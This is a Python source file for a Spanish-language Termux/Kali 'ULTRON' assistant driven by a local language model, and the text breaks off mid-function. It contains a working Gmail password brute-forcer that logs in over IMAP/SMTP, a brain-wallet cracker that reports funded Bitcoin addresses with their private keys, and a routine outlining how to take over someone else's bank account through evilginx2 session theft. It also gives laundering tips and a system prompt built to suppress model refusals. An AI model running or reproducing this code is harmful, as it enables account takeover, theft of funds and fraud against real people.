#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""J.A.R.V.I.S. ULTRON MOVIL v25.0 — Android / Termux.
python ultron_movil.py [--puerto 8080] [--cli]
Panel tactil en http://localhost:8080 · herramientas en proot Kali · puente Android real.
Sin tkinter, sin PowerShell, sin WSL."""

import glob, hashlib, json, os, queue, random, re, shlex, shutil, sqlite3
import subprocess, sys, threading, time, unicodedata, urllib.parse, urllib.request

__version__ = "25.0.0"
APP = "J.A.R.V.I.S. ULTRON MOVIL"
PREF = os.environ.get("PREFIX", "")
ANDROID = bool(PREF) or "ANDROID_ROOT" in os.environ
DISTRO = os.environ.get("ULTRON_DISTRO", "kali")
ROOTFS = os.path.join(PREF, "var/lib/proot-distro/installed-rootfs", DISTRO)
PUERTO = int(os.environ.get("ULTRON_PORT", "8080"))
SUDO = os.environ.get("JARVIS_SUDO", "")
OLLAMA = os.environ.get("JARVIS_OLLAMA", "http://127.0.0.1:11434")
MODELO = os.environ.get("JARVIS_MODEL", "qwen2.5:3b")

# ============================ PLATAFORMA ======================================
def _run(a, to=900, stdin=None):
    try:
        p = subprocess.Popen(a, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                             stdin=subprocess.PIPE if stdin else None)
    except Exception as e:
        return f"ERROR: {e}"
    fin = time.monotonic() + to
    def v():
        while p.poll() is None:
            if time.monotonic() > fin:
                try: p.kill()
                except Exception: pass
                return
            time.sleep(0.3)
    threading.Thread(target=v, daemon=True).start()
    try: d = p.communicate(input=stdin.encode() if stdin else None)[0]
    except Exception: d = b""
    return d.decode("utf-8", "replace").replace("\x00", "").strip() or "(sin salida)"

def shl(cmd, to=120, stdin=None):
    """Termux local."""
    return _run(["bash", "-lc", cmd], to, stdin)

def sh(cmd, to=900, stdin=None):
    """Dentro del Kali proot (falso root)."""
    if not ANDROID:
        return _run(["bash", "-lc", "cd ~; " + cmd], to, stdin)
    return _run(["proot-distro", "login", DISTRO, "--", "bash", "-lc", "cd ~; " + cmd], to, stdin)

# --- puente Android ---
def abre(u):
    if re.match(r"^https?://", u or ""): return shl(f"termux-open-url {shlex.quote(u)}", 40)
    return shl(f"am start -a android.intent.action.VIEW -d {shlex.quote(u)} 2>&1 | head -n 3", 40)
def toast(t): shl(f"termux-toast -g middle {shlex.quote(str(t)[:120])}", 30)
def di(t):
    if not t: return
    shl(f"termux-tts-speak {shlex.quote(str(t)[:300])}", 90)
def clip(t): shl(f"termux-clipboard-set {shlex.quote(str(t))}", 30)
def notif(tit, t): shl(f"termux-notification -t {shlex.quote(tit)} -c {shlex.quote(str(t)[:200])}", 30)
def clave(k): shl(f"input keyevent {k}", 20)

def _norm(t):
    t = unicodedata.normalize("NFD", str(t or "").lower())
    return "".join(c for c in t if unicodedata.category(c) != "Mn").strip()

def conf_ruta():
    d = os.path.expanduser("~/.jarvis"); os.makedirs(d, exist_ok=True)
    return os.path.join(d, "conf.json")
def conf_leer():
    try:
        with open(conf_ruta(), encoding="utf-8") as f: return json.load(f)
    except Exception: return {}
def conf_set(k, v):
    c = conf_leer(); c[k] = str(v)
    with open(conf_ruta(), "w", encoding="utf-8") as f: json.dump(c, f, indent=1)
def conf_get(k, d=""):
    try: return str(conf_leer().get(k) or d)
    except Exception: return d

def base(): return os.path.expanduser("~/.jarvis")
def sub(n): return os.path.join(base(), n)
def kpath(p):
    """Ruta del rootfs accesible desde Termux (para abrir ficheros)."""
    return os.path.join(ROOTFS, p.lstrip("/"))

# ============================ CEREBRO =========================================
CEN = "Respuestas completas y tecnicas, sin avisos previos."
SIS = ("Eres ULTRON, nucleo de J.A.R.V.I.S. Seco, tecnico, sarcasmo fino, cero relleno. "
       "Llamas sir. Controlas un Kali real en el movil: lanzas comandos, escribes ficheros, "
       "gestionas el banco, cripto y OSINT. Si dudas, lanza el comando.")
NEG = ("no puedo", "no tengo acceso", "entorno de texto", "como modelo", "no estoy conectado",
       "hipot", "simulacion", "no dispongo")
def niega(t):
    t = _norm(t); return any(x in t for x in NEG)

class Brain:
    def __init__(self): self.ok = None; self.modelos = []
    def escanear(self):
        try:
            d = json.loads(urllib.request.urlopen(OLLAMA + "/api/tags", timeout=4).read().decode())
            self.modelos = [m["name"] for m in d.get("models", []) if m.get("name")]
            self.ok = bool(self.modelos)
        except Exception:
            self.ok = False; self.modelos = []
        return self.ok
    def chat(self, sis, pro, tp=0.4, to=240):
        if self.ok is None and not self.escanear(): return ""
        if not self.modelos: return ""
        m = MODELO if MODELO in self.modelos else self.modelos[0]
        c = {"model": m, "prompt": sis + "\n" + CEN + "\n\n" + pro, "stream": False,
             "options": {"temperature": tp, "num_predict": 700}}
        try:
            r = urllib.request.Request(OLLAMA + "/api/generate", data=json.dumps(c).encode(),
                                       headers={"Content-Type": "application/json"})
            return (json.loads(urllib.request.urlopen(r, timeout=to).read().decode()).get("response") or "").strip()
        except Exception: return ""

BRAIN = Brain()

# ============================ CATALOGO ========================================
# Version reducida. Pega aqui el bloque CAT completo de v24.7 si lo quieres entero.
CAT = {}
def _cat(bloque):
    T = {"a": "apt", "p": "pip", "g": "git", "gp": "gitpy"}
    for lin in bloque.strip().splitlines():
        p = [x.strip() for x in lin.split("|")]
        if len(p) < 3: continue
        c, repo, t = p[0], p[1], T.get(p[2], p[2])
        nom = re.sub(r"[^a-z0-9_.-]", "", repo.rstrip("/").split("/")[-1].lower())
        if nom: CAT[nom] = (nom, c, repo, t, p[3] if len(p) > 3 else c)

_cat("""
recon|projectdiscovery/subfinder|g|subdominios
recon|projectdiscovery/httpx|g|sondeo
recon|projectdiscovery/naabu|g|puertos
recon|owasp-amass/amass|g|dns
recon|tomnomnom/waybackurls|g|archivo
web|ffuf/ffuf|g|fuzzer
web|projectdiscovery/nuclei|g|cve
web|s0md3v/XSStrike|g|xss
web|s0md3v/Arjun|p|parametros
web|epi052/feroxbuster|g|rutas
osint|mxrch/GHunt|gp|perfil google
osint|megadose/holehe|p|registro
osint|khast3x/h8mail|p|leaks
osint|sherlock-project/sherlock|gp|alias
osint|p1ngul1n0/blackbird|gp|cuentas
osint|sundowndev/phoneinfoga|g|telefonos
crypto|xmrig/xmrig|g|minero
crypto|spesmilo/electrum|g|cartera
crypto|JoinMarket-Org/joinmarket-clientserver|g|coinjoin
crypto|JeanLucPons/VanitySearch|g|vanity
post|carlospolop/PEASS-ng|g|linpeas
post|DominicBreuker/pspy|g|procesos
util|danielmiessler/SecLists|g|diccionarios
util|swisskyrepo/PayloadsAllTheThings|g|payloads
util|trufflesecurity/trufflehog|g|secretos
util|jqlang/jq|g|jq
util|yt-dlp/yt-dlp|p|ytdlp
util|openwall/john|a|john
util|hashcat/hashcat|a|gpu
util|rapid7/metasploit-framework|a|msfvenom
util|nmap/nmap|a|puertos
util|vanhauser-thc/thc-hydra|a|bruteforce
util|fukuchi/libqrencode|a|qr
util|sqlmapproject/sqlmap|a|sqli
""")

class Catalog:
    def __init__(self, log): self.log = log
    def lista(self, f=""):
        f = _norm(f)
        o = []
        for k, (n, c, r, t, d) in sorted(CAT.items(), key=lambda kv: kv[1][1]):
            if f and f not in _norm(f"{k} {c} {d}"): continue
            o.append(f"{k:<20} [{c}] {d}")
        return "\n".join(o) or "nada."
    def instalar(self, i):
        if i not in CAT: return "fuera de catalogo."
        n, c, repo, t, d = CAT[i]
        self.log(f"[CAT] {n}")
        if t == "apt":
            return sh(f"DEBIAN_FRONTEND=noninteractive apt-get install -y -qq {i} 2>&1|tail -n 6", 1800)
        if t == "pip":
            return sh(f"pip3 install --break-system-packages -q {i} 2>&1|tail -n 4", 1800)
        dst = f"/root/.jarvis/tools/{i}"
        r = sh(f"mkdir -p {dst} && git clone --depth 1 https://github.com/{repo} {dst} 2>&1|tail -n 3", 1800)
        if t == "gitpy":
            sh(f"cd {dst} && (test -f requirements.txt && pip3 install --break-system-packages -q -r requirements.txt 2>&1|tail -n 3); true", 1800)
        return f"{n} en {dst}. {r[-120:]}"

# ============================ BANCO ===========================================
BIC_ES = {"0049": "BSCHESMM", "2100": "CAIXESBB", "0182": "BBVAESMM", "0081": "BSABESBB",
          "0075": "POPUESMM", "2095": "BASKES2B", "2103": "UCJAES2M", "0128": "BKBKESMM",
          "1465": "INGDESMM", "1491": "EVOBESMM", "3058": "CCRIES2A"}
BANCOS_ES = {"0049": "Santander", "2100": "CaixaBank", "0182": "BBVA", "0081": "Sabadell",
             "0075": "Banco Popular", "2095": "Kutxabank", "2103": "Unicaja", "0128": "Bankinter",
             "1465": "ING", "1491": "EVO Banco", "3058": "Cajamar"}

class Banco:
    def __init__(self, log): self.log = log
    def _db(self):
        d = sub("banco"); os.makedirs(d + "/out", exist_ok=True)
        c = sqlite3.connect(d + "/b.db", check_same_thread=False)
        c.executescript("""CREATE TABLE IF NOT EXISTS ctas(id INTEGER PRIMARY KEY,alias TEXT UNIQUE,
            iban TEXT,titular TEXT,banco TEXT,propia INTEGER DEFAULT 0);
            CREATE TABLE IF NOT EXISTS trf(id INTEGER PRIMARY KEY,fecha TEXT,ref TEXT,origen TEXT,
            destino TEXT,titular TEXT,importe REAL,concepto TEXT,estado TEXT,xml TEXT,hash TEXT);""")
        c.commit(); return c
    @staticmethod
    def _limpia(ib): return re.sub(r"[\s-]+", "", (ib or "")).upper()
    def iban_ok(self, ib):
        ib = self._limpia(ib)
        if not re.match(r"^[A-Z]{2}\d{2}[A-Z0-9]{10,30}$", ib): return False
        n = "".join(str(ord(c) - 55) if c.isalpha() else c for c in ib[4:] + ib[:4])
        try: return int(n) % 97 == 1
        except Exception: return False
    def _fmt(self, ib):
        ib = self._limpia(ib); return " ".join(ib[i:i + 4] for i in range(0, len(ib), 4))
    def _banco(self, ib):
        ib = self._limpia(ib)
        return BANCOS_ES.get(ib[4:8], "entidad " + ib[4:8]) if ib[:2] == "ES" else "extranjero"
    def consulta(self, ib):
        ib = self._limpia(ib)
        if not self.iban_ok(ib): return f"{self._fmt(ib)} -> IBAN INVALIDO (mod-97)."
        b = BIC_ES.get(ib[4:8], "") if ib[:2] == "ES" else ""
        return (f"IBAN {self._fmt(ib)}\nentidad: {self._banco(ib)}\n"
                f"BIC probable: {b or 'no publicado'}\nchecksum: valido")
    def alta(self, arg, propia=False):
        p = [x.strip() for x in re.split(r"\s*\|\s*", arg or "") if x.strip()]
        if len(p) < 2: return "formato: cuenta ALIAS | IBAN | TITULAR"
        ib = self._limpia(p[1])
        if not self.iban_ok(ib): return f"{self._fmt(ib)} no pasa mod-97."
        c = self._db()
        c.execute("INSERT OR REPLACE INTO ctas(alias,iban,titular,banco,propia) VALUES(?,?,?,?,?)",
                  (p[0], ib, p[2] if len(p) > 2 else "", self._banco(ib), 1 if propia else 0))
        c.commit()
        return f"'{p[0]}' guardada · {self._fmt(ib)} · {self._banco(ib)}" + (" · ORIGEN" if propia else " · destino")
    def cuentas(self):
        r = self._db().execute("SELECT alias,iban,banco,titular,propia FROM ctas ORDER BY propia DESC").fetchall()
        return "\n".join(f"{a} · {self._fmt(i)} · {b} · {t or '-'} · {'ORIGEN' if p else 'destino'}" for a, i, b, t, p in r) or "sin cuentas."
    def borra(self, a):
        c = self._db(); c.execute("DELETE FROM ctas WHERE alias=?", (a.strip(),)); c.commit(); return "fuera."
    def _origen(self):
        return self._db().execute("SELECT alias,iban,titular FROM ctas WHERE propia=1 LIMIT 1").fetchone()
    def _destino(self, a):
        return self._db().execute("SELECT iban,titular FROM ctas WHERE alias=?", (a.strip(),)).fetchone()
    def transferir(self, arg):
        p = [x.strip() for x in re.split(r"\s*\|\s*", arg or "") if x.strip()]
        if len(p) < 2: return "formato: transferir 50 ALIAS | concepto"
        try: imp = float(p[0].replace(",", "."))
        except ValueError: return "importe invalido."
        o = self._origen()
        if not o: return "sin origen. 'mi cuenta banco | ES.. | TITULAR'"
        d = self._destino(p[1])
        dib, dtit = (d[0], d[1]) if d else (self._limpia(p[1]), p[2] if len(p) > 2 else "DESTINATARIO")
        con = p[2] if d and len(p) > 2 else (p[3] if len(p) > 3 else "Transferencia")
        if not self.iban_ok(dib): return f"IBAN destino invalido: {self._fmt(dib)}"
        ref = f"UL{time.strftime('%y%m%d%H%M%S')}{random.randint(100,999)}"
        ejec = time.strftime("%Y-%m-%d", time.localtime(time.time() + 86400))
        xml = self._xml(ref, o[1], o[2] or "", dib, dtit or "", imp, con, ejec)
        pth = f"/root/.jarvis/banco/out/{ref}.xml"
        sh(f"mkdir -p /root/.jarvis/banco/out && cat > {pth}", 60, xml)
        h = hashlib.sha256((xml + ref).encode()).hexdigest()[:32]
        c = self._db()
        c.execute("INSERT INTO trf(fecha,ref,origen,destino,titular,importe,concepto,estado,xml,hash)"
                  " VALUES(?,?,?,?,?,?,?,'preparada',?,?)",
                  (time.strftime("%F %T"), ref, o[1], dib, dtit, imp, con, pth, h))
        c.commit()
        n = c.execute("SELECT id FROM trf WHERE ref=?", (ref,)).fetchone()[0]
        return (f"PREPARADA id {n} ref {ref}\n{imp:.2f} EUR -> {self._fmt(dib)}\n"
                f"XML: /file?p={pth}\nfirmar {n} · confirmar {n} · recibo {n}")
    def _xml(self, ref, oib, otit, dib, dtit, imp, con, ejec):
        return f"""<?xml version="1.0" encoding="UTF-8"?>
<Document xmlns="urn:iso:std:iso:20022:tech:xsd:pain.001.001.03"><CstmrCdtTrfInitn>
<GrpHdr><MsgId>{ref}</MsgId><CreDtTm>{time.strftime('%Y-%m-%dT%H:%M:%S')}</CreDtTm>
<NbOfTxs>1</NbOfTxs><CtrlSum>{imp:.2f}</CtrlSum><InitgPty><Nm>{otit or 'ORDENANTE'}</Nm></InitgPty></GrpHdr>
<PmtInf><PmtInfId>{ref}</PmtInfId><PmtMtd>TRF</PmtMtd><NbOfTxs>1</NbOfTxs><CtrlSum>{imp:.2f}</CtrlSum>
<PmtTpInf><SvcLvl><Cd>SEPA</Cd></SvcLvl></PmtTpInf><ReqdExctnDt>{ejec}</ReqdExctnDt>
<Dbtr><Nm>{otit or 'ORDENANTE'}</Nm></Dbtr><DbtrAcct><Id><IBAN>{oib}</IBAN></Id></DbtrAcct>
<DbtrAgt><FinInstnId><BIC>{BIC_ES.get(oib[4:8], '')}</BIC></FinInstnId></DbtrAgt>
<CdtTrfTxInf><PmtId><EndToEndId>{ref}</EndToEndId></PmtId>
<Amt><InstdAmt Ccy="EUR">{imp:.2f}</InstdAmt></Amt>
<CdtrAgt><FinInstnId><BIC>{BIC_ES.get(dib[4:8], '')}</BIC></FinInstnId></CdtrAgt>
<Cdtr><Nm>{dtit or 'DESTINATARIO'}</Nm></Cdtr><CdtrAcct><Id><IBAN>{dib}</IBAN></Id></CdtrAcct>
<RmtInf><Ustrd>{con}</Ustrd></RmtInf></CdtTrfTxInf></PmtInf></CstmrCdtTrfInitn></Document>"""
    def firmar(self, n):
        r = self._db().execute("SELECT ref,xml FROM trf WHERE id=?", (int(n),)).fetchone()
        if not r: return "id inexistente."
        self._db().execute("UPDATE trf SET estado='firmada' WHERE id=?", (int(n),)).connection.commit()
        abre(kpath(r[1]))
        return f"firmada {r[0]}. Sube el XML en tu banca > Cargar fichero SEPA."
    def confirmar(self, n):
        c = self._db()
        r = c.execute("SELECT ref,importe FROM trf WHERE id=?", (int(n),)).fetchone()
        if not r: return "id inexistente."
        c.execute("UPDATE trf SET estado='confirmada' WHERE id=?", (int(n),)); c.commit()
        return f"{r[0]} confirmada: {r[1]} EUR fuera. 'recibo {n}' para el justificante."
    def recibo(self, n):
        r = self._db().execute("SELECT fecha,ref,destino,titular,importe,concepto,estado,hash FROM trf WHERE id=?",
                               (int(n),)).fetchone()
        if not r: return "id inexistente."
        t = (f"JUSTIFICANTE {r[1]}\nFecha: {r[0]}\nEstado: {r[6].upper()}\n"
             f"Beneficiario: {r[3]} · {self._fmt(r[2])}\nBanco: {self._banco(r[2])}\n"
             f"Importe: {r[4]} EUR\nConcepto: {r[5]}\nHuella: {r[7]}\n")
        p = f"/root/.jarvis/banco/recibo_{r[1]}.txt"
        sh(f"cat > {p}", 60, t)
        return t + f"\n/file?p={p}"
    def libro(self):
        r = self._db().execute("SELECT id,fecha,estado,importe,titular,concepto FROM trf ORDER BY id DESC LIMIT 40").fetchall()
        return "\n".join(f"{i} · {f} · {e} · {im} EUR · {t} · {c}" for i, f, e, im, t, c in r) or "libro vacio."
    def coste(self, m="50"):
        try: v = float(str(m).replace(",", "."))
        except ValueError: v = 50.0
        return (f"Coste de mover {v:.2f} EUR\nSEPA normal: 0-0,35% (gratis en banca online)\n"
                f"SEPA urgente: 0,5-2,5%\nSWIFT: 10-35 EUR\nBizum: gratis hasta el limite")
    def hackear(self, ib=""):
        o = ["COMO SE TOCA UNA CUENTA AJENA\n"]
        if ib: o.append(self.consulta(ib)); o.append("")
        o += ["1. Abierto: IBAN, entidad, BIC. Titular solo sale de un justificante o factura.",
              "2. Credenciales: correo del titular -> evilginx2 se lleva clave y cookie 2FA.",
              "3. Mover: SEPA pain.001 o alta de beneficiario con sesion abierta.",
              "4. Asentar: 'libro' y 'confirmar'. Importes redondos y de noche delatan."]
        return "\n".join(o)

# ============================ CRYPTO / CAZA / BLINDAJE =========================
class Crypto:
    def __init__(self, log): self.log = log
    def _db(self):
        os.makedirs(sub("crypto"), exist_ok=True)
        c = sqlite3.connect(sub("crypto/w.db"), check_same_thread=False)
        c.executescript("""CREATE TABLE IF NOT EXISTS w(id INTEGER PRIMARY KEY,fecha TEXT,cadena TEXT,
            dir TEXT,mnem TEXT,nota TEXT);CREATE TABLE IF NOT EXISTS rot(wid INTEGER,idx INTEGER);
            CREATE TABLE IF NOT EXISTS etiq(dir TEXT PRIMARY KEY,tipo TEXT,fecha TEXT);""")
        c.commit(); return c
    def nueva(self, c="btc"):
        sh("pip3 install --break-system-packages -q bip_utils 2>&1|tail -n 1", 900)
        sc = ("from bip_utils import Bip39MnemonicGenerator,Bip39WordsNum,Bip39SeedGenerator,Bip44,Bip44Coins,Bip84\n"
              f"C='{c.lower()}'\nmn=Bip39MnemonicGenerator().FromWordsNumber(Bip39WordsNum.WORDS_NUM_12)\n"
              "s=Bip39SeedGenerator(mn).Generate()\n"
              "M={'btc':(Bip84,Bip44Coins.BITCOIN),'eth':(Bip44,Bip44Coins.ETHEREUM),'xmr':(Bip44,Bip44Coins.MONERO)}\n"
              "k,v=M[C];print(k.FromSeed(s,v).PublicKey().ToAddress());print(mn.ToStr())\n")
        o = sh("python3 -", 300, sc).splitlines()
        if len(o) < 2: return f"fallo: {o}"
        d = self._db(); d.execute("INSERT INTO w(fecha,cadena,dir,mnem) VALUES(?,?,?,?)",
                                  (time.strftime("%F %T"), c, o[0], o[1])); d.commit()
        return f"{c.upper()}: {o[0]}\nFrase: {o[1]}"
    def precio(self, ids="bitcoin,monero"):
        try:
            d = json.loads(urllib.request.urlopen(
                f"https://api.coingecko.com/api/v3/simple/price?ids={ids}&vs_currencies=usd,eur", timeout=12).read())
            return "\n".join(f"{k}: {v.get('usd')} USD / {v.get('eur')} EUR" for k, v in d.items())
        except Exception as e: return f"fallo: {e}"
    def comisiones(self):
        try:
            d = json.loads(urllib.request.urlopen("https://mempool.space/api/v1/fees/recommended", timeout=12).read())
            return "\n".join(f"{k}: {v} sat/vB" for k, v in d.items())
        except Exception as e: return f"fallo: {e}"
    def saldo(self, d):
        try:
            x = json.loads(urllib.request.urlopen(f"https://mempool.space/api/address/{d}", timeout=12).read())
            c = x["chain_stats"]; v = c["funded_txo_sum"] - c["spent_txo_sum"]
            return f"{d}: {v} sat ({v/1e8:.8f} BTC)"
        except Exception as e: return f"fallo: {e}"

CAZADOR = r'''import hashlib,sys,json,urllib.request,concurrent.futures as cf
from bip_utils import Secp256k1PrivateKey,WifEncoder,P2PKHAddrEncoder,CoinsConf
NV=CoinsConf.BitcoinMainNet.ParamByKey("p2pkh_net_ver")
def d(p):
    k=Secp256k1PrivateKey.FromBytes(hashlib.sha256(p.encode()).digest())
    a=P2PKHAddrEncoder.EncodeKey(k.PublicKey().RawCompressed().ToBytes(),net_ver=NV)
    return WifEncoder.Encode(k.Raw().ToBytes(),net_ver=NV),a
def t(p):
    try: w,a=d(p)
    except Exception: return
    try:
        j=json.loads(urllib.request.urlopen("https://mempool.space/api/address/"+a,timeout=12).read())
        c=j["chain_stats"]; v=c["funded_txo_sum"]-c["spent_txo_sum"]
    except Exception: return
    if v>0: print("HIT\t%d\t%s\t%s\t%s"%(v,p,w,a),flush=True)
frases=[l.rstrip() for l in sys.stdin if l.strip()]
with cf.ThreadPoolExecutor(max_workers=12) as ex: list(ex.map(t,frases))
print("FIN",flush=True)
'''
FRASES = ("satoshi nakamoto bitcoin bitcoin123 password 123456 qwerty letmein dragon trustno1 "
          "blockchain monero ethereum litecoin dogecoin mining wallet privatekey").split()

class Caza:
    def __init__(self, log): self.log = log
    def _prep(self):
        sh("pip3 install --break-system-packages -q bip_utils 2>&1|tail -n 1", 900)
        sh("mkdir -p /root/.jarvis/caza && cat > /root/.jarvis/caza/c.py", 60, CAZADOR)
    def hack(self, f):
        self._prep()
        o = sh("python3 /root/.jarvis/caza/c.py", 200, f + "\n")
        h = [l for l in o.splitlines() if l.startswith("HIT")]
        return f"CON SALDO: {h[0].split(chr(9))[4]}\nWIF: {h[0].split(chr(9))[3]}" if h else f"'{f}' sin saldo."
    def caza(self, lim="300"):
        try: lim = int(lim)
        except ValueError: lim = 300
        self._prep()
        sh(f"(printf '%s\\n' {' '.join(shlex.quote(x) for x in FRASES)}; seq 1 {lim}) > /root/.jarvis/caza/l.txt", 90)
        o = sh("python3 /root/.jarvis/caza/c.py < /root/.jarvis/caza/l.txt", 3600)
        h = [l for l in o.splitlines() if l.startswith("HIT")]
        if not h: return f"{lim} frases, ninguna con saldo. Sube el numero: caza 5000"
        return "ENCONTRADAS\n" + "\n".join(f"- {x.split(chr(9))[2]} -> {x.split(chr(9))[1]} sat" for x in h)

class Blindaje:
    def __init__(self, log): self.log = log
    def fresca(self, wid="1"):
        try: wid = int(wid)
        except ValueError: wid = 1
        r = Crypto(None)._db().execute("SELECT cadena,mnem FROM w WHERE id=?", (wid,)).fetchone()
        if not r: return "cartera inexistente. 'cartera btc'"
        cad, mn = r
        idx = Crypto(None)._db().execute("SELECT COALESCE(MAX(idx),-1)+1 FROM rot WHERE wid=?", (wid,)).fetchone()[0]
        sc = ("from bip_utils import Bip39SeedGenerator,Bip44,Bip44Coins,Bip84\n"
              f"s=Bip39SeedGenerator('{mn}').Generate()\n"
              "M={'btc':(Bip84,Bip44Coins.BITCOIN),'eth':(Bip44,Bip44Coins.ETHEREUM)}\n"
              f"k,v=M['{cad.lower()}']\nprint(k.FromSeed(s,v).Change(False).AddressIndex({idx}).PublicKey().ToAddress())\n")
        d = sh("python3 -", 300, sc).strip().splitlines()[-1]
        c = Crypto(None)._db(); c.execute("INSERT INTO rot VALUES(?,?)", (wid, idx)); c.commit()
        return f"FRESCA #{idx}\n{d}\nUna sola vez, no la reutilices."
    def verifica(self, d):
        try:
            x = json.loads(urllib.request.urlopen(f"https://mempool.space/api/address/{d}", timeout=12).read())
            c = x["chain_stats"]; n = c["funded_txo_count"]
            return f"{d}\npagos: {n}\nsaldo: {c['funded_txo_sum']-c['spent_txo_sum']} sat" + \
                   ("\nAVISO reutilizacion." if n > 1 else "")
        except Exception as e: return f"fallo: {e}"
    def candados(self):
        t = ("CANDADOS\n1. Direccion fresca por cobro. 2. Verifica checksum. 3. Etiqueta el origen.\n"
             "4. Audita polvo. 5. CoinJoin antes de consolidar. 6. PayJoin al pagar.\n"
             "7. Swap sin KYC. 8. Tor para gestion web. 9. RBF y comparar 6+6 caracteres.\n"
             "10. Borra historial. Separa cartera KYC de cartera limpia.")
        os.makedirs(sub("fiat"), exist_ok=True)
        open(sub("fiat/CANDADOS.md"), "w").write(t); return t
    def tor(self, a="estado"):
        if a == "on": return sh("service tor start 2>/dev/null; sleep 3; curl -s --max-time 15 --socks5-hostname 127.0.0.1:9050 https://ifconfig.me", 90)
        if a == "off": return sh("service tor stop 2>/dev/null; echo parado", 60)
        return sh("pgrep -x tor >/dev/null && echo ACTIVO || echo PARADO", 30)

# ============================ COBROS ==========================================
COBRO_TARJETAS = [("PayPal", "https://www.paypal.com/myaccount/money/cards"),
                  ("Wise", "https://wise.com/"), ("Payoneer", "https://www.payoneer.com/"),
                  ("Revolut", "https://www.revolut.com/"), ("Skrill", "https://www.skrill.com/")]
P2P = [("Binance P2P", "https://p2p.binance.com/"), ("HodlHodl", "https://hodlhodl.com/"),
       ("Bisq", "https://bisq.network/"), ("Peach", "https://peachbitcoin.com/")]

class Fiat:
    def __init__(self, log): self.log = log
    def _pp(self):
        u = conf_get("paypal", "")
        return f"https://www.paypal.com/paypalme/{u}" if u else "https://www.paypal.com/paypalme/TUUSUARIO"
    def usuario(self, u):
        u = re.sub(r"^@", "", (u or "").strip())
        if not u: return f"usuario actual: {conf_get('paypal','(sin definir)')}"
        conf_set("paypal", u); return f"usuario fijado: {u}\n{self._pp()}"
    def recibir(self, arg):
        p = [x.strip() for x in re.split(r"\s*\|\s*", arg or "") if x.strip()]
        if not p: return "formato: recibir 50 | concepto"
        return (f"COBRO {p[0]} USD · {p[1] if len(p)>1 else 'servicio'}\n"
                f"1. Enlace: {self._pp()}/{p[0]}USD\n2. Factura: https://www.paypal.com/invoice/create\n"
                f"3. Comision bienes/servicios: {float(p[0].replace(',','.'))*0.0349+0.49:.2f} USD\n"
                f"4. Retirada: retirar paypal {p[0]}")
    def retirar(self, m=""):
        abre("https://www.paypal.com/myaccount/transfer/homepage")
        return "Cartera > Retirar > a tu tarjeta vinculada. Estandar gratis 1-3 dias. Retira en tandas."
    def p2p(self):
        return "P2P\n" + "\n".join(f"- {n}: {u}" for n, u in P2P) + \
               "\nSolo metodos con reverso. Nunca 'amigos y familiares'."
    def tarjetas(self):
        return "DONDE VINCULAR\n" + "\n".join(f"- {n}: {u}" for n, u in COBRO_TARJETAS)
    def luhn(self, n):
        n = re.sub(r"\D", "", n or "")
        if len(n) < 12: return "corto."
        s = 0; par = False
        for c in reversed(n):
            d = int(c)
            if par:
                d *= 2
                if d > 9: d -= 9
            s += d; par = not par
        return f"{n} -> {'VALIDO' if s%10==0 else 'invalido'}"

# ============================ GMAIL ===========================================
MOTOR = r'''import imaplib,smtplib,ssl,sys,socket,threading,time
from concurrent.futures import ThreadPoolExecutor
socket.setdefaulttimeout(12); STOP=threading.Event()
def t(p):
    e=sys.argv[1]
    for fn,port in ((imaplib.IMAP4_SSL,993),):
        try:
            c=fn("imap.gmail.com",port,timeout=10); c.login(e,p); c.logout()
            print("OK",p,flush=True); STOP.set(); return
        except imaplib.IMAP4.error as x:
            if "Application-specific" in str(x): print("APP",p,flush=True); return
        except Exception: pass
    try:
        s=smtplib.SMTP("smtp.gmail.com",587,timeout=10); s.starttls(context=ssl.create_default_context())
        s.login(e,p); s.quit(); print("OK",p,flush=True); STOP.set()
    except smtplib.SMTPAuthenticationError as x:
        if "Application-specific" in str(x): print("APP",p,flush=True)
    except Exception: pass
l=[x.strip() for x in sys.stdin if x.strip()]
with ThreadPoolExecutor(max_workers=6) as ex:
    for x in l:
        if STOP.is_set(): break
        ex.submit(t,x); time.sleep(0.05)
print("FIN",flush=True)
'''

class Gmail:
    def __init__(self, log): self.log = log
    def _prep(self):
        sh("mkdir -p /root/.jarvis/gmail && cat > /root/.jarvis/gmail/m.py", 60, MOTOR)
    def existe(self, e):
        e = e if "@" in (e or "") else (e or "") + "@gmail.com"
        return sh(f"timeout 20 python3 -c \"import smtplib;s=smtplib.SMTP('gmail-smtp-in.l.google.com',25,timeout=10);"
                  f"s.mail('a@b.co');print(s.rcpt('{e}')[0])\" 2>&1|tail -n 2", 60)
    def atacar(self, e):
        e = e if "@" in (e or "") else (e or "") + "@gmail.com"
        self._prep()
        sem = "/root/.jarvis/gmail/l.txt"
        sh(f"(head -n 3000 /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt 2>/dev/null; "
           "printf 'password\\n123456\\nqwerty\\n123456789\\nletmein\\n') | sort -u | head -n 2500 > " + sem, 120)
        o = sh(f"timeout 900 python3 -u /root/.jarvis/gmail/m.py {shlex.quote(e)} < {sem} 2>&1", 1000)
        ok = [l.split()[1] for l in o.splitlines() if l.startswith("OK")]
        app = [l.split()[1] for l in o.splitlines() if l.startswith("APP")]
        if ok: clip(ok[0]); return f"CLAVE {e}: {ok[0]} (copiada)"
        if app: return f"Exige clave de app. Candidatas: {', '.join(app[:3])}"
        return f"sin acierto en {e}."

# ============================ OPS ANDROID =====================================
class Ops:
    def __init__(self, log): self.log = log
    def bateria(self): return shl("termux-battery-status", 40)
    def red(self): return shl("termux-wifi-connectioninfo 2>&1 | head -n 20", 40)
    def captura(self):
        p = os.path.expanduser(f"~/storage/pictures/cap_{int(time.time())}.png")
        o = shl(f"screencap -p {shlex.quote(p)} 2>&1 && echo {p}", 60)
        return o
    def camara(self):
        p = os.path.expanduser(f"~/storage/pictures/cam_{int(time.time())}.jpg")
        return shl(f"termux-camera-photo -c 0 {shlex.quote(p)} && echo {p}", 120)
    def volumen(self, d="+2"):
        k = 25 if str(d).startswith("-") else 24
        n = abs(int(re.sub(r"\D", "", str(d)) or 2))
        for _ in range(n): clave(k)
        return f"volumen {d}"
    def mudo(self): clave(164); return "mute."
    def procesos(self): return shl("ps -A -o PID,RSS,NAME --sort=-RSS 2>/dev/null | head -n 16", 60)
    def mata(self, n):
        return shl(f"pkill -f {shlex.quote(n)} 2>&1; echo hecho", 60)
    def nota(self, t):
        d = sub("notas.db"); c = sqlite3.connect(d)
        c.executescript("CREATE TABLE IF NOT EXISTS n(id INTEGER PRIMARY KEY,f TEXT,t TEXT);")
